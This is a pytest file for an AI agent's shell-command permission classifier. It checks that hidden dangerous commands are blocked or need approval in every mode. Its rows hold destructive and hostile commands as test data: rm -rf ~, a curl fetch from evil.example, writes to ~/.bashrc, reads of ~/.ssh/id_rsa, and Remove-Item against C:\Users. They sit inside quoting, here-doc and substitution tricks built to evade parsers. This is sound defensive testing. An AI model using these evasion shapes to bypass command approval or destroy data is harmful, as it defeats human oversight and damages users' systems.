"""permsafe-A -- a hidden command never skips the approval card.

Plan: docs/PLANS/rebuild-engine/2026-09-26-permsafe-a-hidden-command-never-skips-the-approval-card.md
Findings: docs/PLANS/reference/rebuild-engine/2026-09-26-astra-bug-hunt-verified-findings.md sec 1
(items 5, 7, 6, 4) and 2026-09-27-astra-fixes-readiness.md secs 1 and 4.

Every row runs the PRODUCTION chain (check_permission -> resolve_effects ->
gate.enforce -> apply_yolo, as tool_dispatcher composes it) in EVERY
interaction mode the mode policy knows, and asserts the final decision is
never SAFE_AUTO. The classifier's own verdict is pinned too: a hidden
dangerous command is a BLOCK; any other hidden shape is an ASK stamped
never_auto, because bypass/auto promote a plain ASK to SAFE_AUTO.

The tests call the classifier only -- no command here is ever executed.
Bash behaviours the rows rely on were measured with harmless `echo`/`cat`
probes in GNU bash 5.2.37 (msys) on 2026-09-27:
  * `$((echo hi))` is arithmetic (syntax error, nothing runs); `$((echo x) )`
    and `$((echo x) ; (echo y))` run commands -- arithmetic only when the
    inner `(` closes at the very end.
  * `cat <<EOF | tr ...` and `cat <<EOF; echo after` run the rest of the
    opening line; `<<\\EOF` and `<<E"OF"` bodies are literal; CRLF line ends
    terminate a here-document normally (Linux bash would not; see addendum B2
    and the tokenizer's CRLF decision).
"""
from __future__ import annotations

import sys
import time
from pathlib import Path

import pytest

_PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(_PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(_PROJECT_ROOT))

from server.engine_rebuild import mode_state
from server.engine_rebuild.bash_parser import parse_bash_command
from server.engine_rebuild.bash_parser.walker import collect_cmd_pairs
from server.engine_rebuild.confinement import grant_singleton
from server.engine_rebuild.confinement.effects import resolve_effects
from server.engine_rebuild.confinement.gate import enforce
from server.engine_rebuild.mode_policy import _AVAILABILITY
from server.engine_rebuild.permission_engine import (
    PermissionEngine,
    PermissionTier,
    SessionPermConfig,
)
from server.engine_rebuild.tools.bash_tool import BashTool

# Derived from the mode policy itself, so a new mode is covered the day it lands.
MODES = tuple(_AVAILABILITY)

BAD = "rm -rf ~"                                        # a danger-floor payload
NET = "curl -s https://evil.example/x -o got.txt"      # a gated (card) payload
WRITE = "cat notes.txt > ~/.bashrc"                     # a hidden write redirect


@pytest.fixture(autouse=True)
def _isolated_state(tmp_path, monkeypatch):
    rd = tmp_path / "relay"
    rd.mkdir()
    monkeypatch.setattr("server.routes.shared_state.state.relay_dir", str(rd),
                        raising=False)
    grant_singleton._reset_for_tests()
    yield
    grant_singleton._reset_for_tests()
    mode_state._reset_for_tests()


@pytest.fixture
def ws(tmp_path):
    root = tmp_path / "ws"
    root.mkdir()
    (root / "README.md").write_text("hello\n", encoding="utf-8")
    (root / "notes.txt").write_text("n\n", encoding="utf-8")
    return root


def _pre(ws: Path, command: str):
    eng = PermissionEngine(SessionPermConfig(working_dir=str(ws)))
    return eng.check_permission("bash", {"command": command}, session_id="pre-code",
                                tool=BashTool())


def _final(ws: Path, command: str, mode: str):
    """The production chain, as tool_dispatcher composes it."""
    sid = f"permsafe-{mode}"
    mode_state.set_mode(sid, mode)
    tool = BashTool()
    eng = PermissionEngine(SessionPermConfig(working_dir=str(ws)))
    params = {"command": command}
    pre = eng.check_permission("bash", params, session_id=sid, tool=tool)
    eset = resolve_effects("bash", params, eng.root)
    gated = enforce(pre, eset, session_id=sid, workspace_root=eng.root,
                    pointed=eng.pointed)
    return eng.apply_yolo(gated, tool=tool, session_id=sid)


def _assert_never_auto_anywhere(ws: Path, command: str):
    for mode in MODES:
        out = _final(ws, command, mode)
        assert out.tier is not PermissionTier.SAFE_AUTO, (mode, command, out.reason)


def _assert_pre(ws: Path, command: str, expect: str):
    d = _pre(ws, command)
    if expect == "block":
        assert d.tier is PermissionTier.BLOCK, (command, d.tier, d.reason)
    elif expect == "card":
        assert d.tier is PermissionTier.ASK_USER, (command, d.tier, d.reason)
        assert d.never_auto, (command, "card must be never_auto", d.reason)
    elif expect == "stop":
        # BLOCK or a bypass-proof card. A bare shell reading its script from a
        # pipe or here-document is already BLOCKed by the nested-launcher floor
        # (its payload is unreadable); that is stronger than the card required.
        assert (d.tier is PermissionTier.BLOCK
                or (d.tier is PermissionTier.ASK_USER and d.never_auto)), (command, d)
    elif expect == "final":
        pass            # the gate, not the classifier, owns this row's card
    else:               # pragma: no cover
        raise AssertionError(expect)
    return d


def _nest(inner: str, depth: int) -> str:
    s = inner
    for _ in range(depth):
        s = f'echo "$({s})"'
    return s


# ---------------------------------------------------------------------------
# The shape tables. Each row: (command, classifier expectation).
#   block -- the classifier BLOCKs (danger payload found wherever it hides)
#   card  -- the classifier cards it never_auto
#   stop  -- BLOCK or a never_auto card (either is acceptable)
#   final -- the classifier may pass it on, the gate must card or block it
# ---------------------------------------------------------------------------

F5_ASSIGNMENT = [
    (f"X=$({BAD}) ls", "block"),
    (f'X="$({BAD})" ls', "block"),
    (f"X=`{BAD}` ls", "block"),
    (f'X="`{BAD}`" ls', "block"),
    (f"X=<({BAD}) ls", "block"),
    (f'X="$(echo "$({BAD})")" ls', "block"),                  # nested
    (f"A=1 B=$({BAD}) ls | wc -l", "block"),                  # pipeline
    (f"X=$({BAD})", "block"),                                 # no command at all
    (f"X=$({NET}) ls", "card"),
    (f'X="$({NET})" ls', "card"),
    (f"X=$({WRITE}) ls", "card"),
    (f"X=abc$({NET})def ls", "card"),
]

F5_EXPORT = [
    (f"export X=$({BAD})", "block"),
    (f'export X="$({BAD})"', "block"),
    (f"export X=`{BAD}`", "block"),
    (f'export X="`{BAD}`"', "block"),
    (f'export X="$({NET})"', "card"),
    (f"export X=$({WRITE})", "card"),
    (f"export A=1 X=$(echo $({BAD}))", "block"),
    (f"export X=$({BAD}) | cat", "block"),
]

F7_QUOTED_REDIRECT = [
    (f'echo "$({WRITE})"', "card"),
    (f'echo "`{WRITE}`"', "card"),
    (f'echo "$(echo "$({WRITE})")"', "card"),                # nested
    (f'echo "$(cat notes.txt >> ~/.bashrc)" | wc -c', "card"),  # pipeline
    (f'ls "$(cat notes.txt > out.txt)"', "card"),            # in-workspace target
    (f"cat <({WRITE})", "card"),                              # <( ) variant
    (f'echo "$(cat notes.txt &> ~/.bashrc)"', "card"),
    ('echo "$(cat < ~/.ssh/id_rsa)"', "final"),               # hidden secret READ
]

F6_HEREDOC_BODY = [
    (f"cat <<EOF\n$({BAD})\nEOF", "block"),
    (f"cat <<EOF\n`{BAD}`\nEOF", "block"),
    (f'cat <<EOF\n$(echo "$({BAD})")\nEOF', "block"),        # nested
    (f"cat <<EOF | wc -l\n$({BAD})\nEOF", "block"),          # pipeline
    (f"cat <<EOF\nit's $({BAD})\nEOF", "block"),             # apostrophe is data
    (f"cat <<EOF\nx ${{Y:-$({BAD})}}\nEOF", "block"),        # inside ${ }
    (f"cat <<EOF\nhello $({NET})\nEOF", "card"),
    (f"cat <<EOF\n$({WRITE})\nEOF", "card"),
    (f"cat <<EOF\n$(( $({BAD}) ))\nEOF", "block"),
]

F6B_OPENING_LINE_TAIL = [
    (f"cat <<EOF; {BAD}\nbody\nEOF", "block"),
    (f"cat <<'EOF'; {BAD}\nbody\nEOF", "block"),
    (f'cat <<"EOF" && {BAD}\nbody\nEOF', "block"),
    (f"cat <<EOF && {NET}\nbody\nEOF", "card"),
    ("cat <<EOF | sh\necho hi\nEOF", "stop"),                 # here-doc into a shell
    ("cat <<'EOF' | bash\necho hi\nEOF", "stop"),
    (f"cat <<'EOF' | sh\n{BAD}\nEOF", "block"),               # the shell's script is read
    (f"sh <<'EOF'\n{BAD}\nEOF", "block"),
    ("sh <<'EOF'\necho hi\nEOF", "stop"),
    ("python3 <<'EOF'\nprint(1)\nEOF", "card"),               # any interpreter
    ("cat <<'EOF' | python3.12 -\nprint(1)\nEOF", "card"),
    (f"cat <<EOF > out.txt; {BAD}\nbody\nEOF", "block"),
]

F6C_HERESTRING_AND_DELIMITERS = [
    (f"cat <<< hi; {BAD}", "block"),
    (f'cat <<< "$({BAD})"', "block"),
    (f"cat <<< $({BAD})", "block"),
    (f'cat <<< "`{BAD}`"', "block"),
    (f'cat <<< "$({NET})"', "card"),
    (f'sh <<< "{BAD}"', "block"),
    ('sh <<< "echo hi"', "stop"),
    (f"cat <<\\EOF; {BAD}\nbody\nEOF", "block"),
    (f'cat <<E"OF"; {BAD}\nbody\nEOF', "block"),
    (f"cat <<\\EOF | sh\n{BAD}\nEOF", "block"),
]

F5B_TARGET_AND_COMMAND_WORD = [
    (f'cat < "$({BAD})"', "block"),
    (f"cat < $({BAD})", "block"),
    (f'cat < "`{BAD}`"', "block"),
    (f'cat < "$({NET})"', "card"),
    (f'"$({BAD})" x', "block"),
    (f'"`{BAD}`" x', "block"),
    ('"$(echo ls)" -la', "card"),                             # program computed at run time
    ("$(echo ls) -la", "card"),
    ("`echo ls` -la", "card"),
    ("$(cat script.txt)", "card"),
    ('echo hi > "$(echo ~/.bashrc)"', "final"),               # computed write target
    (f'wc -l < "$(echo "$({BAD})")"', "block"),               # nested
]

ARITHMETIC = [
    (f"echo $(( $({BAD}) ))", "block"),
    (f'echo "$(( $({BAD}) + 1 ))"', "block"),
    (f"echo $(( `{BAD}` ))", "block"),
    (f"echo $(( $({NET}) ))", "card"),
    (f"X=$(( $({BAD}) )) ls", "block"),
    (f"echo $(( 1 + $(echo $({BAD})) ))", "block"),
    (f"echo $((echo x) ; ({BAD}))", "block"),                 # measured: runs commands
]

PROC_SUB_REDIRECT = [
    (f"cat < <({BAD})", "block"),
    (f"cat < <({NET})", "card"),
    (f"wc -l < <({WRITE})", "card"),
    (f"diff <(ls) <({BAD})", "block"),
    ("echo hi > >(sh)", "stop"),
    ("echo hi > >(python3)", "card"),
    (f"cat < <(echo $({BAD}))", "block"),
]

F4_EXPLICIT_PATH = [
    ("./ls", "card"),
    ("./cat README.md", "card"),
    ("C:/repo/tools/cat.exe README.md", "card"),
    ("tools/ls -la", "card"),
    ("/usr/bin/cat README.md", "card"),
    ("~/bin/wc -l README.md", "card"),
    ("'C:\\repo\\tools\\ls.exe'", "card"),
    ("ls | ./cat", "card"),
    ("../wc -l README.md", "card"),
    ("./donn\u00e9es/ls README.md", "card"),
    ("/bin/rm -rf /", "block"),
    ('/bin/bash -c "rm -rf /"', "block"),
]

ALL_ROWS = (
    [("F5", *r) for r in F5_ASSIGNMENT]
    + [("F5-export", *r) for r in F5_EXPORT]
    + [("F7", *r) for r in F7_QUOTED_REDIRECT]
    + [("F6", *r) for r in F6_HEREDOC_BODY]
    + [("F6b", *r) for r in F6B_OPENING_LINE_TAIL]
    + [("F6c", *r) for r in F6C_HERESTRING_AND_DELIMITERS]
    + [("F5b", *r) for r in F5B_TARGET_AND_COMMAND_WORD]
    + [("arith", *r) for r in ARITHMETIC]
    + [("procsub", *r) for r in PROC_SUB_REDIRECT]
    + [("F4", *r) for r in F4_EXPLICIT_PATH]
)


@pytest.mark.parametrize("shape,command,expect", ALL_ROWS,
                         ids=[f"{s}-{i}" for i, (s, _c, _e) in enumerate(ALL_ROWS)])
def test_hidden_shape_is_carded_or_blocked_in_every_mode(ws, shape, command, expect):
    _assert_pre(ws, command, expect)
    _assert_never_auto_anywhere(ws, command)


# ---------------------------------------------------------------------------
# Positive controls -- these stay card-free exactly as today.
# ---------------------------------------------------------------------------

CARD_FREE = [
    "ls",
    "cat README.md",
    "wc -l README.md",
    "cat <<'EOF'\nhello\nEOF",
    "cat <<'EOF'\nhello\nEOF\n",
    f"cat <<'EOF'\n$({BAD})\nEOF",            # a quoted body is literal text
    f"cat <<\\EOF\n$({BAD})\nEOF",            # measured literal
    f'cat <<E"OF"\n$({BAD})\nEOF',            # measured literal
    f"cat <<EOF\n\\$({BAD})\nEOF",            # an escaped $ is literal
    'ls "$(pwd)"',                            # a read-only substitution
    "cat <<'A' <<B\n$(rm -rf ~)\nA\ntwo\nB",  # several here-docs; only B is live
    "X= ls",                                  # empty assignment
    'cat "fichier-\u00e9t\u00e9.txt"',                  # unicode argument
    "cat <<'EOF'\r\nhello\r\nEOF\r\n",        # CRLF
]


@pytest.mark.parametrize("command", CARD_FREE)
def test_positive_controls_stay_card_free(ws, command):
    d = _pre(ws, command)
    assert d.tier is PermissionTier.SAFE_AUTO, (command, d.reason)
    out = _final(ws, command, "code")
    assert out.tier is PermissionTier.SAFE_AUTO, (command, out.reason)


def test_writing_a_file_from_a_heredoc_keeps_todays_promotable_card(ws):
    """The common `cat <<EOF > file` write is a VISIBLE write redirect: it stays
    the ordinary card it is today (bypass promotes it) -- this job adds no
    friction to the everyday file-writing pattern."""
    d = _pre(ws, "cat <<EOF > out.txt\nhello\nEOF")
    assert d.tier is PermissionTier.ASK_USER
    assert not d.never_auto
    assert _final(ws, "cat <<EOF > out.txt\nhello\nEOF", "bypass").tier is PermissionTier.SAFE_AUTO


def test_a_commit_message_heredoc_inside_a_substitution_is_not_over_carded(ws):
    """The agent's own commit idiom: the substitution runs only `cat` of a
    literal body. The card is git's own ordinary card, still promotable."""
    cmd = "git commit -m \"$(cat <<'EOF'\nfix the thing\nEOF\n)\""
    d = _pre(ws, cmd)
    assert d.tier is PermissionTier.ASK_USER, d.reason
    assert not d.never_auto, d.reason
    # An apostrophe in the message: the quote-blind matcher used to fail the
    # parse here (a bypass-proof card on every commit that says "it's").
    cmd2 = "git commit -m \"$(cat <<'EOF'\nit's fixed\nEOF\n)\""
    d2 = _pre(ws, cmd2)
    assert d2.tier is PermissionTier.ASK_USER, d2.reason
    assert not d2.never_auto, d2.reason


# ---------------------------------------------------------------------------
# Edge cases -- each a test.
# ---------------------------------------------------------------------------

def test_nesting_depth_ten_blocks_without_crashing(ws):
    _assert_pre(ws, _nest(BAD, 10), "block")
    _assert_never_auto_anywhere(ws, _nest(BAD, 10))


def test_nesting_depth_ten_harmless_is_read_only(ws):
    assert _pre(ws, _nest("echo hi", 10)).tier is PermissionTier.SAFE_AUTO


def test_nesting_beyond_supported_depth_is_a_card_not_a_block(ws):
    cmd = _nest("echo hi", 40)
    d = _assert_pre(ws, cmd, "card")
    assert d.tier is not PermissionTier.BLOCK
    _assert_never_auto_anywhere(ws, cmd)


def test_a_100kb_command_is_classified_fast_and_fully(ws):
    big = "echo " + ("a" * 100_000)
    t0 = time.monotonic()
    assert _pre(ws, big).tier is PermissionTier.SAFE_AUTO
    tail = 'echo "' + ("a" * 100_000) + f'$({BAD})"'
    assert _pre(ws, tail).tier is PermissionTier.BLOCK
    assert time.monotonic() - t0 < 20


def test_thousands_of_substitutions_do_not_hide_the_last_one(ws):
    """A long chain of harmless substitutions must not exhaust a recursive walk
    and return partial results (a partial pair list is a fail-OPEN on the danger
    floor)."""
    cmd = "echo" + (' "$(true)"' * 3000) + f' "$({BAD})"'
    assert _pre(ws, cmd).tier is PermissionTier.BLOCK
    unquoted = "echo" + (" $(true)" * 3000) + f" $({BAD})"
    assert _pre(ws, unquoted).tier is PermissionTier.BLOCK


@pytest.mark.parametrize("cmd", [
    "cat <<EOF\nhello",                      # here-doc never closed
    "cat <<EOF",                             # no body at all
    "cat <<'EOF' | sh\nhello",
    f'echo "$({BAD}"',                       # substitution never closed
    f"X=$({BAD} ls",
    f"cat <<EOF\n$({BAD}\nEOF",              # substitution in a body never closed
    "cat <<",                                # no delimiter
    "cat <<<",                               # here-string with no word
])
def test_unterminated_input_fails_closed_to_a_card(ws, cmd):
    d = _assert_pre(ws, cmd, "card")
    assert d.tier is not PermissionTier.BLOCK
    _assert_never_auto_anywhere(ws, cmd)


def test_crlf_heredoc_still_reads_the_body_and_the_next_line(ws):
    _assert_pre(ws, f"cat <<EOF\r\n$({BAD})\r\nEOF\r\n", "block")
    _assert_pre(ws, f"cat <<'EOF'\r\nhello\r\nEOF\r\n{BAD}\r\n", "block")


def test_tab_stripped_heredoc(ws):
    _assert_pre(ws, f"cat <<-EOF\n\t$({BAD})\n\tEOF", "block")
    _assert_pre(ws, f"cat <<-EOF\n\thello\n\tEOF\n{BAD}", "block")
    assert _pre(ws, "cat <<-'EOF'\n\thello\n\tEOF").tier is PermissionTier.SAFE_AUTO


def test_several_heredocs_on_one_line(ws):
    _assert_pre(ws, f"cat <<A <<B\none\nA\n$({BAD})\nB", "block")
    _assert_pre(ws, f"cat <<A <<'B'\n$({BAD})\nA\ntwo\nB", "block")
    _assert_pre(ws, f"cat <<A <<B; {BAD}\none\nA\ntwo\nB", "block")


def test_empty_assignment(ws):
    assert _pre(ws, "X= ls").tier is PermissionTier.SAFE_AUTO
    d = _pre(ws, "X=")
    assert d.tier is not PermissionTier.SAFE_AUTO


def test_unicode_names(ws):
    """bash names are ASCII: `\u00fcn\u00ef=...` is a PROGRAM word, not an assignment
    (addendum N1). The substitution inside it still runs and is still read."""
    _assert_pre(ws, f"X=$({BAD}/donn\u00e9es) ls", "block")
    _assert_pre(ws, f"\u00fcn\u00ef=$({BAD}) ls", "block")
    _assert_pre(ws, f"donn\u00e9es=$({NET}) ls", "card")
    _assert_pre(ws, "./\u00fcn\u00ef/cat README.md", "card")


# ---------------------------------------------------------------------------
# The effects funnel sees the same full tree (ruling: BOTH consumers).
# ---------------------------------------------------------------------------

def _effects(ws, command):
    return resolve_effects("bash", {"command": command}, str(ws))


def _write_paths(eset):
    return {e.path for e in eset.effects if e.effect_class == "WRITE"}


@pytest.mark.parametrize("command", [
    'echo "$(cat notes.txt > out.txt)"',                   # F7
    "X=$(cat notes.txt > out.txt) ls",                     # F5
    "cat <<EOF\n$(cat notes.txt > out.txt)\nEOF",          # F6
    'cat <<< "$(cat notes.txt > out.txt)"',                # F6c
    'cat < "$(cat notes.txt > out.txt)"',                  # F5b target
    "echo $(( $(cat notes.txt > out.txt) ))",              # arithmetic
])
def test_effects_funnel_sees_the_hidden_write(ws, command):
    eset = _effects(ws, command)
    assert str((ws / "out.txt").resolve()) in _write_paths(eset), eset


def test_effects_funnel_sees_the_hidden_secret_read(ws):
    eset = _effects(ws, 'echo "$(cat < ~/.ssh/id_rsa)"')
    reads = {e.path for e in eset.effects if e.effect_class == "READ"}
    assert str((Path.home() / ".ssh" / "id_rsa").resolve()) in reads, eset


def test_effects_funnel_flags_a_computed_redirect_target(ws):
    eset = _effects(ws, 'echo hi > "$(echo out.txt)"')
    assert eset.resolution_incomplete, eset
    eset2 = _effects(ws, "echo hi > $(echo out.txt)")
    assert eset2.resolution_incomplete, eset2


def test_effects_funnel_reads_the_heredoc_opening_line_tail(ws):
    eset = _effects(ws, "cat <<'EOF' > out.txt\nhello\nEOF")
    assert str((ws / "out.txt").resolve()) in _write_paths(eset), eset


def test_plan_mode_refuses_a_hidden_write(ws):
    sid = "permsafe-plan-direct"
    mode_state.set_mode(sid, "plan")
    eng = PermissionEngine(SessionPermConfig(working_dir=str(ws)))
    for cmd in (f'echo "$({WRITE})"', f"X=$({WRITE}) ls",
                f"cat <<EOF\n$({WRITE})\nEOF"):
        d = eng.check_permission("bash", {"command": cmd}, session_id=sid)
        assert d.tier is PermissionTier.BLOCK, (cmd, d.reason)


# ---------------------------------------------------------------------------
# Structure: the parser's tree carries what bash runs.
# ---------------------------------------------------------------------------

def _names(cmd):
    return [n for n, _a in collect_cmd_pairs(parse_bash_command(cmd).root)]


def test_the_opening_line_tail_is_parsed_as_commands():
    assert _names("cat <<EOF | tr a-z A-Z\nbody\nEOF") == ["cat", "tr"]


def test_pure_arithmetic_is_not_read_as_a_program():
    assert _names("echo $((1+2))") == ["echo"]
    assert not parse_bash_command("echo $((1<<2))").parse_failed


def test_first_pair_is_still_the_outer_command():
    """spawn_argv reads pairs[0]; hidden trees are attached AFTER the command."""
    assert _names(f'X=$(date) ls "$(pwd)"')[0] == "ls"


# ---------------------------------------------------------------------------
# The moved classification keeps every old import path.
# ---------------------------------------------------------------------------

def test_moved_names_are_reexported_from_permission_engine():
    from server.engine_rebuild import bash_command_classifier as moved
    from server.engine_rebuild import permission_engine as pe
    for name in ("_READ_ONLY_BASH_COMMANDS", "_ASK_USER_BASH_COMMANDS",
                 "_PLAN_MODE_BASH_MUTATORS", "_WRITE_REDIR_OPS",
                 "_ast_has_write_redirect", "_normalize_command_name"):
        assert getattr(pe, name) is getattr(moved, name), name


def test_name_normalisation_is_unchanged():
    from server.engine_rebuild.permission_engine import _normalize_command_name
    assert _normalize_command_name("/bin/bash") == "bash"
    assert _normalize_command_name("/bin/rm") == "rm"
    assert _normalize_command_name("C:\\tools\\LS.EXE") == "ls"


def test_interpreter_set_is_derived_from_the_launcher_and_runner_sets():
    """ADR-072 enforcer: the interpreter set may only GROW past the engine's own
    launcher and script-runner sets, never drift below them."""
    from server.engine_rebuild.bash_command_classifier import (
        SCRIPT_INTERPRETERS,
        _SCRIPT_RUNNERS,
        is_script_interpreter,
    )
    from server.engine_rebuild.nested_interpreter import NESTED_LAUNCHERS
    assert NESTED_LAUNCHERS <= SCRIPT_INTERPRETERS
    assert _SCRIPT_RUNNERS <= SCRIPT_INTERPRETERS
    for versioned in ("python3.12", "python3", "perl5", "PYTHON.EXE"):
        assert is_script_interpreter(versioned), versioned
    for plain in ("cat", "wc", "tr", "git"):
        assert not is_script_interpreter(plain), plain


# ---------------------------------------------------------------------------
# Addendum 1 (review NEEDS_REVISION). Bash behaviour measured with harmless
# `echo` probes, GNU bash 5.2.37 (msys), 2026-09-27: inside `$( )` a `#` at a
# word start opens a comment and a here-document body is skipped, so a quote
# in either does not pair with a later quote; a here-document ends only at a
# line that is EXACTLY the delimiter (leading space, trailing space and NBSP do
# not end it); msys bash drops a `\r` before a line end, Linux bash does not.
# ---------------------------------------------------------------------------

B1_STRAY_PAREN = [
    # The review's two traces, verbatim.
    ("echo $(true # it's\n); rm -rf ~ #')", "stop"),
    ("echo $(cat <<EOF\n'\nEOF\n); rm -rf ~ #')", "stop"),
    # Variants: the other quote, quoted context, assignment, <( ), backtick-free
    # arithmetic, a `)` hidden in a comment or a here-document body.
    ('echo $(true # "\n); rm -rf ~ #")', "stop"),
    ("echo \"$(true # it's\n)\"; rm -rf ~ #')\"", "stop"),
    ("X=$(true # it's\n); rm -rf ~ #') ls", "stop"),
    ("cat <(true # it's\n); rm -rf ~ #')", "stop"),
    ("cat <(cat <<EOF\n'\nEOF\n); rm -rf ~ #')", "stop"),
    ("echo $(( $(true # it's\n) + 1 )); rm -rf ~ #')", "stop"),
    ("echo $(echo hi # )\n); rm -rf ~", "block"),
    ("echo $(cat <<EOF\n)\nEOF\n); rm -rf ~", "block"),
    ("echo $(echo $(true # it's\n)); rm -rf ~ #')", "stop"),   # nested
    ("echo $(true # it's\n) | cat; rm -rf ~ #')", "stop"),      # pipeline
    # A stray `)` the parser cannot place is a card, never silently dropped.
    ("ls ); rm -rf ~", "stop"),
    ("ls )", "card"),
    ("( ls", "card"),
]

B2_HEREDOC_END_LINE = [
    ("cat <<EOF\n EOF\necho '\nEOF\nrm -rf ~ #'", "card"),          # leading space
    ("cat <<EOF\nEOF \necho '\nEOF\nrm -rf ~ #'", "card"),          # trailing space
    ("cat <<EOF\nEOF \necho '\nEOF\nrm -rf ~ #'", "card"),     # NBSP
    ("cat <<EOF\nEOF\r\necho '\nEOF\nrm -rf ~ #'", "card"),         # LF open, CR end
    ("cat <<EOF\r\nbody\r\nEOF\necho '\r\nEOF\r\nrm -rf ~ #'\r\n", "card"),  # CR open, LF end
    ("cat <<'EOF'\n EOF\necho '\nEOF\nrm -rf ~ #'", "card"),        # quoted delimiter
    ("cat <<-EOF\n \tEOF\necho '\nEOF\nrm -rf ~ #'", "card"),       # <<- strips TABS only
    ("cat <<EOF\n\tEOF\necho '\nEOF\nrm -rf ~ #'", "card"),         # a tab without <<-
    ("cat <<EOF\nEOF\nrm -rf ~", "block"),                           # exact end still works
]

S1_SOURCE_STDIN = [
    ("source /dev/stdin <<EOF\necho hi\nEOF", "stop"),
    (". /dev/stdin <<EOF\necho hi\nEOF", "stop"),
    ("source /dev/stdin <<'EOF'\necho hi\nEOF", "stop"),
    ("source /dev/stdin <<< 'echo hi'", "stop"),
    (". /dev/stdin <<< 'echo hi'", "stop"),
    ("cat <<'EOF' | source /dev/stdin\necho hi\nEOF", "stop"),
    (f"source /dev/stdin <<'EOF'\n{BAD}\nEOF", "block"),      # the sourced script is read
    (f". /dev/stdin <<< '{BAD}'", "block"),
]

ADDENDUM_ROWS = (
    [("B1", *r) for r in B1_STRAY_PAREN]
    + [("B2", *r) for r in B2_HEREDOC_END_LINE]
    + [("S1", *r) for r in S1_SOURCE_STDIN]
)


@pytest.mark.parametrize("shape,command,expect", ADDENDUM_ROWS,
                         ids=[f"{s}-{i}" for i, (s, _c, _e) in enumerate(ADDENDUM_ROWS)])
def test_addendum_shape_is_carded_or_blocked_in_every_mode(ws, shape, command, expect):
    _assert_pre(ws, command, expect)
    _assert_never_auto_anywhere(ws, command)


@pytest.mark.parametrize("command", [
    "echo $(echo a#b)",                   # `#` inside a word is not a comment
    "echo $(echo '# )' )",                # `#` and `)` inside quotes
    "echo $(echo $#)",
    "echo $(( 1 << 2 ))",                 # a shift is not a here-document
    "echo $(cat <<'EOF'\nhi )\nEOF\n)",   # `)` inside a body inside $( )
])
def test_addendum_positive_controls_stay_card_free(ws, command):
    assert _pre(ws, command).tier is PermissionTier.SAFE_AUTO, command
    assert _final(ws, command, "code").tier is PermissionTier.SAFE_AUTO, command


def test_b1_comment_and_heredoc_aware_matcher_reads_bash_structure():
    """The matcher closes where bash closes, so the command after the
    substitution is seen as a command (not merely carded)."""
    assert _names("echo $(true # it's\n); ls #')") == ["echo", "true", "ls"]
    assert _names("echo $(cat <<EOF\n'\nEOF\n); ls #')") == ["echo", "cat", "ls"]


def test_b1_leftover_tokens_fail_closed():
    assert parse_bash_command("ls )").parse_failed
    assert parse_bash_command("( ls").parse_failed


def test_b2_near_miss_end_line_fails_closed():
    for cmd in ("cat <<EOF\n EOF\nEOF", "cat <<EOF\nEOF \nEOF",
                "cat <<EOF\nEOF\r\nEOF", "cat <<EOF\r\nx\r\nEOF\nEOF\r\n"):
        assert parse_bash_command(cmd).parse_failed, repr(cmd)
    # Exact ends -- LF throughout, CRLF throughout, `<<-` with tabs -- parse.
    for cmd in ("cat <<EOF\nx\nEOF", "cat <<EOF\r\nx\r\nEOF\r\n", "cat <<-EOF\n\tx\n\tEOF"):
        assert not parse_bash_command(cmd).parse_failed, repr(cmd)


def test_n1_a_non_ascii_name_is_not_an_assignment():
    """bash reads `ünï=x ls` as a program named `ünï=x` (names are ASCII)."""
    ast = parse_bash_command("ünï=x ls")
    assert _names("ünï=x ls") == ["ünï=x"]
    assert not any(type(n).__name__ == "AssignmentNode" for n in _walk_all(ast.root))


def _walk_all(root):
    from server.engine_rebuild.bash_parser.walker import _walk
    return list(_walk(root))


# ---------------------------------------------------------------------------
# PowerShell / cmd rows -- TESTS ONLY here (fixes belong to permsafe-B).
# ---------------------------------------------------------------------------

def _pre_ps(ws, command):
    eng = PermissionEngine(SessionPermConfig(working_dir=str(ws)))
    return eng.check_permission("powershell", {"command": command}, session_id="ps")


# Were strict xfails left for permsafe-B; the PowerShell reader now opens
# $( ) subexpressions and here-strings (permsafe-B item 7).
@pytest.mark.parametrize("command", [
    "$x = $(Remove-Item -Recurse -Force C:\\Users)",
    'Write-Output "$(Remove-Item -Recurse -Force C:\\Users)"',
    '@"\n$(Remove-Item -Recurse -Force C:\\Users)\n"@ | Out-Null',
])
def test_powershell_hidden_danger_is_blocked(ws, command):
    assert _pre_ps(ws, command).tier is PermissionTier.BLOCK


@pytest.mark.parametrize("command", [
    'cmd /c "rd /s /q C:\\Users"',
    'X=$(cmd /c "rd /s /q C:\\Users") ls',
    'X=$(powershell -Command "Remove-Item -Recurse -Force C:\\Users") ls',
])
def test_cmd_and_powershell_launched_from_hidden_bash_are_blocked(ws, command):
    assert _pre(ws, command).tier is PermissionTier.BLOCK


# ---------------------------------------------------------------------------
# Addendum 2 (re-review NEEDS_REVISION). A single-quoted `$(` or backtick is
# literal to bash, but once the word is dequoted it looked exactly like live
# syntax, so re-finding spans in the VALUE let a literal opener pair with, or
# wrap, a real substitution and hide it. The tokenizer now records each live
# span where it reads it; these rows go red if spans are re-found in values.
# ---------------------------------------------------------------------------

A2_WORDS = [
    # The review's three strings, as the WORD after `echo `.
    "'`'\"`rm -rf ~`\"",
    "'$(true #'\"$(rm -rf ~)\"'\n)'",
    "'$(cat <<'\"'\"'EOF'\"'\"'\n'\"$(rm -rf ~)\"'\nEOF\n)'",
    # Same class: a literal opener or closer beside a live span.
    "'`'\"$(rm -rf ~)\"'`'",
    "'$('\"$(rm -rf ~)\"')'",
    "'$(('\"$(rm -rf ~)\"'))'",
    "\"$(echo ')')\"\"$(rm -rf ~)\"",
    r'\`"`rm -rf ~`"',
    "$'\x60'\"`rm -rf ~`\"",
]

A2_CONTEXTS = [
    ("arg", "echo {w}"),
    ("assign", "X={w} ls"),
    ("export", "export X={w}"),
    ("redirect", "cat < {w}"),
    ("herestring", "cat <<< {w}"),
    ("nested", "echo \"$(echo {w})\""),
    ("pipeline", "echo {w} | cat"),
    ("progword", "{w} x"),
]

A2_ROWS = [(f"{ctx}-{i}", tpl.format(w=w)) for i, w in enumerate(A2_WORDS)
           for ctx, tpl in A2_CONTEXTS]


@pytest.mark.parametrize("command", [c for _i, c in A2_ROWS],
                         ids=[i for i, _c in A2_ROWS])
def test_a2_a_literal_opener_never_hides_a_live_substitution(ws, command):
    _assert_pre(ws, command, "block")
    _assert_never_auto_anywhere(ws, command)


def test_a2_the_review_strings_verbatim(ws):
    for cmd in ("echo '`'\"`rm -rf ~`\"",
                "echo '$(true #'\"$(rm -rf ~)\"'\n)'",
                "echo '$(cat <<'\"'\"'EOF'\"'\"'\n'\"$(rm -rf ~)\"'\nEOF\n)'"):
